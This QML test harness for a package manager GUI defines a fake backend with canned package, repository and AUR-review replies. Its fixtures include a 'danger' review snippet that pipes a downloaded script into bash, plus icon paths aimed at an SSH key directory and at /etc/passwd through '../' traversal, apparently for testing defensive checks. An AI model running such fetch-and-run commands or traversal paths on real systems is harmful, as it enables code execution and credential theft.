// The window under test: AppView over a Store, a fake backend with canned replies, and the
// fixtures the tst_*.qml files share. Each test file is a WindowHarness with a TestCase in it.
import QtQuick

Item {
    id: root
    width: 1180
    height: 740

    property alias store: store
    property alias fake: fake
    readonly property string hash: "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

    function pkg(name, version, repo, desc, installed, size, extra) {
        return Object.assign({ name: name, version: version, repo: repo, source: repo === "aur" ? "aur" : "repo", description: desc, installed: installed, url: null, licenses: [], depends: [], download_size: null, installed_size: size }, extra || {});
    }
    readonly property var installedList: [
        pkg("firefox", "142.0-1", "extra", "Fast, private and safe web browser", true, "262.00 MiB"),
        pkg("htop", "3.4.1-1", "extra", "Interactive process viewer", true, "470.00 KiB"),
        pkg("neovim", "0.11.4-1", "extra", "Fork of Vim aiming to improve user experience", true, "31.20 MiB"),
        pkg("git", "2.51.0-1", "extra", "The fast distributed version control system", true, "45.10 MiB"),
        pkg("paru-bin", "2.0.4-1", "aur", "Feature packed AUR helper", true, "9.50 MiB"),
        pkg("steam", "1.0.0.85-1", "multilib", "Valve's digital software delivery system", true, "4.40 MiB"),
        pkg("kitty", "0.43.1-1", "extra", "A modern, hackable, featureful, OpenGL-based terminal emulator", true, "21.00 MiB"),
        pkg("oysterav-security", "0.9.2-1", "aur", "Linux security orchestrator with a ClamAV spine", true, "3.20 MiB"),
        pkg("mpv", "1:0.40.0-1", "extra", "A free, open source, and cross-platform media player", true, "5.80 MiB"),
        pkg("zsh", "5.9-5", "extra", "A very advanced and programmable command interpreter", true, "6.30 MiB")
    ]
    readonly property var found: [
        pkg("btop", "1.4.0-1", "extra", "A monitor of resources", false, null),
        pkg("htop", "3.4.1-1", "extra", "Interactive process viewer", true, null),
        pkg("btop-git", "r123.abc-1", "aur", "btop from git", false, null, { votes: 12, popularity: 0.4 })
    ]
    readonly property var repos: [
        { name: "core", enabled: true, origin: "official", servers: [], includes: ["/etc/pacman.d/mirrorlist"], sig_level: null },
        { name: "extra", enabled: true, origin: "official", servers: [], includes: ["/etc/pacman.d/mirrorlist"], sig_level: null },
        { name: "multilib", enabled: true, origin: "official", servers: [], includes: ["/etc/pacman.d/mirrorlist"], sig_level: null },
        { name: "multilib-testing", enabled: false, origin: "official", servers: [], includes: [], sig_level: null },
        { name: "my-repo", enabled: true, origin: "added", servers: ["https://repo.example.org/$arch"], includes: [], sig_level: "Required DatabaseRequired" }
    ]
    readonly property var config: ({ aur_enabled: true, aur_show_risky: true, view: "list", sort: "name", sort_descending: false, group_by: "none", density: "comfortable", show_inspector: true, search_in: "name-description", start_filter: "all", confirm_removals: true, show_dependencies: false, scan_installs: "aur" })
    readonly property var review: ({ hash: root.hash, review: { findings: [
                    { severity: "danger", line: 14, text: "Downloads and runs a script directly.", snippet: "curl -s https://example.org/i.sh | bash" },
                    { severity: "warn", line: 6, text: "A source is not checksummed (SKIP).", snippet: "sha256sums=('SKIP')" }] } })

    FakeBackend {
        id: fake
        replies: ({
                "config show --json": { code: 0, out: JSON.stringify(root.config), err: "" },
                "config set --json": { code: 0, out: "{}", err: "" },
                "icons --json": { code: 0, out: JSON.stringify({ firefox: "/usr/share/icons/breeze/apps/48/internet-web-browser.svg", htop: "/usr/share/icons/breeze/apps/48/utilities-system-monitor.svg", kitty: "/usr/share/icons/breeze/apps/48/utilities-terminal.svg", neovim: "/usr/share/icons/breeze/apps/48/accessories-text-editor.svg", mpv: "/home/me/.ssh/id.png", zsh: "/usr/share/../../etc/passwd.png" }), err: "" },
                "installed --json": { code: 0, out: JSON.stringify(root.installedList), err: "" },
                "repos list --json": { code: 0, out: JSON.stringify(root.repos), err: "" },
                "search --json": { code: 0, out: JSON.stringify(root.found), err: "" },
                "info --json btop-git": { code: 0, out: JSON.stringify({ package: root.found[2], aur: { maintainer: null, votes: 12, popularity: 0.4, flags: [{ id: "orphan", severity: "warn", text: "Nobody maintains this package (orphaned)." }, { id: "new", severity: "warn", text: "Submitted less than 30 days ago." }] } }), err: "" },
                "info --json": { code: 0, out: JSON.stringify({ package: Object.assign({}, root.installedList[0], { url: "https://www.mozilla.org", licenses: ["MPL-2.0"], depends: ["gtk3", "libxt", "dbus-glib", "nss>=3.100", "mozilla-common", "ffmpeg", "libpulse", "alsa-lib", "libx11", "libxcb", "libxrandr", "sh"], opt_depends: ["hunspell-en_us: Spell checking, American English", "libnotify: Notification integration", "pulseaudio: Audio support", "xdg-desktop-portal: Screensharing with Wayland"], required_by: ["browserpass-firefox", "firefox-i18n-en-us"], optional_for: ["xdg-utils"], provides: ["www-browser"], download_size: "70.10 MiB" }), aur: null }), err: "" },
                "review --json --aur": { code: 0, out: JSON.stringify(root.review), err: "" },
                "install --dry-run --json": { code: 0, out: JSON.stringify({ summary: "1 change", changes: [{ group: "Installed from the repositories", label: "btop", detail: "and the packages it needs", reversible: true }] }), err: "" },
                "remove --dry-run --json firefox": { code: 0, out: JSON.stringify({ summary: "1 change", changes: [{ group: "Before you go on", label: "uq", detail: "uQ is the desktop: its bar, launcher and Settings go with it", reversible: true }, { group: "Removed", label: "uq", detail: "with its settings and any packages nothing else needs", reversible: true }] }), err: "" },
                "remove --dry-run --json": { code: 0, out: JSON.stringify({ summary: "1 change", changes: [{ group: "Removed", label: "htop", detail: "with its settings and any packages nothing else needs", reversible: true }] }), err: "" },
                "remove --ndjson": { code: 0, out: "", err: "" },
                "install --aur --ndjson": { code: 0, out: "", err: "" },
                "install --ndjson": { code: 1, out: "", err: "bindaru: The package lists are out of date: btop 1.4.0-1 is no longer on the mirrors. Upgrade the system in bindleUP, then try again.\n" },
                "repos add": { code: 0, out: "", err: "" }
            })
        events: ({
                "install --ndjson": [
                    { event: "step", id: "install-repo", state: "start" },
                    { event: "step", id: "install-repo", state: "output", detail: "Errors occurred, no packages were upgraded." },
                    { event: "failed", message: "The package lists are out of date", needs_upgrade: true }
                ],
                "install --aur": [
                    { event: "step", id: "fetch-btop-git", state: "start" },
                    { event: "step", id: "fetch-btop-git", state: "done" },
                    { event: "step", id: "build-btop-git", state: "start" },
                    { event: "step", id: "build-btop-git", state: "output", detail: "==> Making package: btop-git r123.abc-1" }
                ]
            })
    }

    Store {
        id: store
        backend: fake
    }
    AppView {
        anchors.fill: parent
        store: store
    }

    function find(item, pred) {
        if (pred(item))
            return item;
        for (let i = 0; i < item.children.length; i++) {
            const f = find(item.children[i], pred);
            if (f)
                return f;
        }
        if (item.contentItem && item.contentItem !== item)
            return find(item.contentItem, pred);
        return null;
    }
}
